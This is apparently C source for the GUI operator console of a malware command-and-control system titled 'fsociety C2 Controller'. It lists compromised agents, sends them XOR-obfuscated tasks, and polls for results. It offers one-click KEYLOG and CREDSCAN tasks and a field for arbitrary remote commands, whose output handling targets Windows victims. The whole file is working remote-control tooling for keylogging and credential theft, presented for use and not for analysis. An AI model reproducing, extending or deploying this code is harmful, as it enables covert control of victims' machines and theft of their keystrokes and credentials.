#include <gtk/gtk.h>

#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <sys/types.h>
#include <unistd.h>

#include "client.h"

/** Maximum C2 response size, including the terminating NUL. */
#define GUI_RESPONSE_MAX 65536U
/** Agent identifier length, matching the server slot size. */
#define UI_AGENT_ID_MAX 64U
/** Maximum length of a single operator command. */
#define UI_CMD_MAX 512U
/** Delay between two result polls while a task is outstanding. */
#define UI_POLL_INTERVAL_MS 500U
/** Receive timeout bounding a single request to the C2. */
#define UI_RECV_TIMEOUT_SEC 2U

/*
 * GTK callbacks and the poll worker thread carry no context parameter, so a
 * single static UI state is kept here (documented exception, standards §11).
 */
static GtkWidget *s_output_view;
static GtkWidget *s_agent_header;
static GtkWidget *s_agent_list;
static GtkWidget *s_cmd_entry;
static char s_selected_agent[UI_AGENT_ID_MAX];
/* Bumped on every send/selection change to cancel stale poll workers. */
static gint s_poll_generation;

/** Worker argument: the TASK to send and the RESULT to poll afterward. */
typedef struct poll_arg_s {
    char *task_cmd;
    char *result_cmd;
    gint generation;
} poll_arg_s;

/* Connect to the C2, send one command, and read the reply until the server
 * closes the connection. The caller owns the returned buffer. */
static char *gui_request(const char *cmd)
{
    int sock = connect_to_server();
    if (sock < 0) {
        return NULL;
    }

    struct timeval timeout = {UI_RECV_TIMEOUT_SEC, 0};
    (void)setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));

    const size_t len = strlen(cmd);
    char enc[UI_CMD_MAX + UI_AGENT_ID_MAX + 8U];
    if (len > sizeof(enc)) {
        close(sock);
        return NULL;
    }
    memcpy(enc, cmd, len);
    controller_xor(enc, len);

    size_t sent = 0U;
    while (sent < len) {
        const ssize_t n = send(sock, enc + sent, len - sent, 0);
        if (n <= 0) {
            close(sock);
            return NULL;
        }
        sent += (size_t)n;
    }

    char *buf = calloc(GUI_RESPONSE_MAX, 1U);
    if (buf == NULL) {
        close(sock);
        return NULL;
    }

    size_t used = 0U;
    while (used + 1U < GUI_RESPONSE_MAX) {
        const ssize_t n = recv(sock, buf + used, GUI_RESPONSE_MAX - used - 1U, 0);
        if (n <= 0) {
            break;
        }
        used += (size_t)n;
    }

    close(sock);

    if (used > 0U) {
        controller_xor(buf, used);
    }
    buf[used] = '\0';
    return buf;
}

/* Strip carriage returns and repair invalid UTF-8 so the text can be
 * inserted into a GtkTextBuffer, which rejects non-UTF-8 input. Windows
 * command output is typically OEM/ANSI encoded and uses CRLF. */
static gchar *sanitize_text(const char *text)
{
    gchar *valid = g_utf8_make_valid(text, -1);
    GString *clean = g_string_sized_new((gsize)strlen(valid));

    for (const gchar *p = valid; *p != '\0'; p++) {
        if (*p != '\r') {
            g_string_append_c(clean, *p);
        }
    }

    if (valid != text) {
        g_free(valid);
    }
    return g_string_free(clean, FALSE);
}

static void append_output(const char *text)
{
    gchar *clean = sanitize_text(text);

    GtkTextBuffer *buffer =
        gtk_text_view_get_buffer(GTK_TEXT_VIEW(s_output_view));
    GtkTextIter end;
    gtk_text_buffer_get_end_iter(buffer, &end);
    gtk_text_buffer_insert(buffer, &end, clean, -1);
    gtk_text_buffer_insert(buffer, &end, "\n", -1);

    g_free(clean);
}

static void clear_output(void)
{
    GtkTextBuffer *buffer =
        gtk_text_view_get_buffer(GTK_TEXT_VIEW(s_output_view));
    gtk_text_buffer_set_text(buffer, "", -1);
}

/* Idle callback: append a poll result on the main thread. */
static gboolean ui_append(gpointer data)
{
    char *text = (char *)data;
    append_output(text);
    free(text);
    return G_SOURCE_REMOVE;
}

/* Return true when the text contains no printable character. */
static bool is_blank(const char *text)
{
    if (text == NULL) {
        return true;
    }
    for (const char *p = text; *p != '\0'; p++) {
        if (!g_ascii_isspace((guchar)*p)) {
            return false;
        }
    }
    return true;
}

/* Background worker: send the task, then poll for its result until it
 * arrives, the agent is reselected, or the C2 becomes unreachable. */
static gpointer poll_worker(gpointer data)
{
    poll_arg_s *arg = (poll_arg_s *)data;
    char *ack = gui_request(arg->task_cmd);

    if (ack == NULL) {
        gdk_threads_add_idle(ui_append, g_strdup("[!] cannot reach the C2"));
        goto done;
    }
    if (strcmp(ack, "OK") != 0) {
        gdk_threads_add_idle(ui_append, g_strdup(ack));
        free(ack);
        goto done;
    }
    free(ack);

    while (g_atomic_int_get(&s_poll_generation) == arg->generation) {
        g_usleep(UI_POLL_INTERVAL_MS * 1000U);
        if (g_atomic_int_get(&s_poll_generation) != arg->generation) {
            break;
        }

        char *resp = gui_request(arg->result_cmd);
        if (resp == NULL) {
            gdk_threads_add_idle(ui_append, g_strdup("[!] no response"));
            break;
        }
        if (strcmp(resp, "NONE") != 0) {
            if (is_blank(resp)) {
                free(resp);
                gdk_threads_add_idle(ui_append, g_strdup("[no output]"));
            } else {
                gdk_threads_add_idle(ui_append, resp);
            }
            break;
        }
        free(resp);
    }

done:
    g_free(arg->task_cmd);
    g_free(arg->result_cmd);
    g_free(arg);
    return NULL;
}

/* Send a task to the selected agent, then poll for its result. */
static void send_to_agent(const char *task)
{
    if (s_selected_agent[0] == '\0') {
        append_output("[!] no agent selected");
        return;
    }
    if (task == NULL || task[0] == '\0') {
        return;
    }

    char echo[UI_CMD_MAX + 4U] = {0};
    (void)snprintf(echo, sizeof(echo), "> %s", task);
    append_output(echo);

    char task_cmd[UI_CMD_MAX + UI_AGENT_ID_MAX + 8U] = {0};
    (void)snprintf(task_cmd, sizeof(task_cmd), "TASK %s %s", s_selected_agent,
                   task);

    char result_cmd[UI_AGENT_ID_MAX + 8U] = {0};
    (void)snprintf(result_cmd, sizeof(result_cmd), "RESULT %s", s_selected_agent);

    g_atomic_int_inc(&s_poll_generation);

    poll_arg_s *arg = g_new0(poll_arg_s, 1U);
    arg->task_cmd = g_strdup(task_cmd);
    arg->result_cmd = g_strdup(result_cmd);
    arg->generation = g_atomic_int_get(&s_poll_generation);

    g_thread_unref(g_thread_new("ctrl-poll", poll_worker, arg));
}

static void on_agent_selected(GtkListBox *box, GtkListBoxRow *row, gpointer data)
{
    (void)box;
    (void)data;
    if (row == NULL) {
        return;
    }

    GtkWidget *label = gtk_bin_get_child(GTK_BIN(row));
    const char *agent_id = gtk_label_get_text(GTK_LABEL(label));
    (void)snprintf(s_selected_agent, sizeof(s_selected_agent), "%s", agent_id);

    /* Cancel any poll worker still running for the previous agent. */
    g_atomic_int_inc(&s_poll_generation);

    char header[UI_AGENT_ID_MAX + 16U] = {0};
    (void)snprintf(header, sizeof(header), "Agent: %s", agent_id);
    gtk_label_set_text(GTK_LABEL(s_agent_header), header);

    clear_output();
    append_output("[*] agent selected");
}

static void on_list_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget;
    (void)data;

    char *response = gui_request("LIST");
    if (response == NULL) {
        append_output("[!] cannot reach the C2");
        return;
    }

    GList *children = gtk_container_get_children(GTK_CONTAINER(s_agent_list));
    for (GList *l = children; l != NULL; l = l->next) {
        gtk_widget_destroy(GTK_WIDGET(l->data));
    }
    g_list_free(children);

    char *line = strtok(response, "\n");
    while (line != NULL) {
        GtkWidget *row = gtk_label_new(line);
        gtk_list_box_insert(GTK_LIST_BOX(s_agent_list), row, -1);
        gtk_widget_show(row);
        line = strtok(NULL, "\n");
    }
    free(response);
}

static void on_send_clicked(GtkWidget *widget, gpointer data)
{
    (void)widget;
    (void)data;

    const char *cmd = gtk_entry_get_text(GTK_ENTRY(s_cmd_entry));
    if (strlen(cmd) == 0) {
        return;
    }
    send_to_agent(cmd);
    gtk_entry_set_text(GTK_ENTRY(s_cmd_entry), "");
}

static void on_quick_task(GtkWidget *widget, gpointer data)
{
    (void)widget;
    send_to_agent((const char *)data);
}

static GtkWidget *build_left_panel(void)
{
    GtkWidget *left = gtk_box_new(GTK_ORIENTATION_VERTICAL, 5);

    s_agent_list = gtk_list_box_new();
    gtk_widget_set_size_request(s_agent_list, 220, -1);
    gtk_box_pack_start(GTK_BOX(left), s_agent_list, TRUE, TRUE, 0);
    g_signal_connect(s_agent_list, "row-selected",
                     G_CALLBACK(on_agent_selected), NULL);

    GtkWidget *btn_list = gtk_button_new_with_label("Refresh agents");
    gtk_box_pack_start(GTK_BOX(left), btn_list, FALSE, FALSE, 0);
    g_signal_connect(btn_list, "clicked", G_CALLBACK(on_list_clicked), NULL);

    return left;
}

static GtkWidget *build_right_panel(void)
{
    GtkWidget *right = gtk_box_new(GTK_ORIENTATION_VERTICAL, 5);

    s_agent_header = gtk_label_new("No agent selected");
    gtk_box_pack_start(GTK_BOX(right), s_agent_header, FALSE, FALSE, 0);

    GtkWidget *scroll = gtk_scrolled_window_new(NULL, NULL);
    gtk_box_pack_start(GTK_BOX(right), scroll, TRUE, TRUE, 0);
    s_output_view = gtk_text_view_new();
    gtk_text_view_set_editable(GTK_TEXT_VIEW(s_output_view), FALSE);
    gtk_container_add(GTK_CONTAINER(scroll), s_output_view);

    GtkWidget *cmd_box = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 5);
    gtk_box_pack_start(GTK_BOX(right), cmd_box, FALSE, FALSE, 5);

    GtkWidget *btn_keylog = gtk_button_new_with_label("KEYLOG");
    gtk_box_pack_start(GTK_BOX(cmd_box), btn_keylog, FALSE, FALSE, 0);
    g_signal_connect(btn_keylog, "clicked", G_CALLBACK(on_quick_task),
                     (gpointer)"KEYLOG");

    GtkWidget *btn_credscan = gtk_button_new_with_label("CREDSCAN");
    gtk_box_pack_start(GTK_BOX(cmd_box), btn_credscan, FALSE, FALSE, 0);
    g_signal_connect(btn_credscan, "clicked", G_CALLBACK(on_quick_task),
                     (gpointer)"CREDSCAN");

    s_cmd_entry = gtk_entry_new();
    gtk_entry_set_placeholder_text(GTK_ENTRY(s_cmd_entry), "command...");
    gtk_box_pack_start(GTK_BOX(cmd_box), s_cmd_entry, TRUE, TRUE, 0);

    GtkWidget *btn_send = gtk_button_new_with_label("SEND");
    gtk_box_pack_start(GTK_BOX(cmd_box), btn_send, FALSE, FALSE, 0);
    g_signal_connect(btn_send, "clicked", G_CALLBACK(on_send_clicked), NULL);

    return right;
}

int main(int argc, char *argv[])
{
    gtk_init(&argc, &argv);

    GtkWidget *window = gtk_window_new(GTK_WINDOW_TOPLEVEL);
    gtk_window_set_title(GTK_WINDOW(window), "fsociety C2 Controller");
    gtk_window_set_default_size(GTK_WINDOW(window), 900, 600);
    g_signal_connect(window, "destroy", G_CALLBACK(gtk_main_quit), NULL);

    GtkWidget *hbox = gtk_box_new(GTK_ORIENTATION_HORIZONTAL, 5);
    gtk_container_add(GTK_CONTAINER(window), hbox);
    gtk_box_pack_start(GTK_BOX(hbox), build_left_panel(), FALSE, FALSE, 5);
    gtk_box_pack_start(GTK_BOX(hbox), build_right_panel(), TRUE, TRUE, 5);

    gtk_widget_show_all(window);
    gtk_main();
    return 0;
}
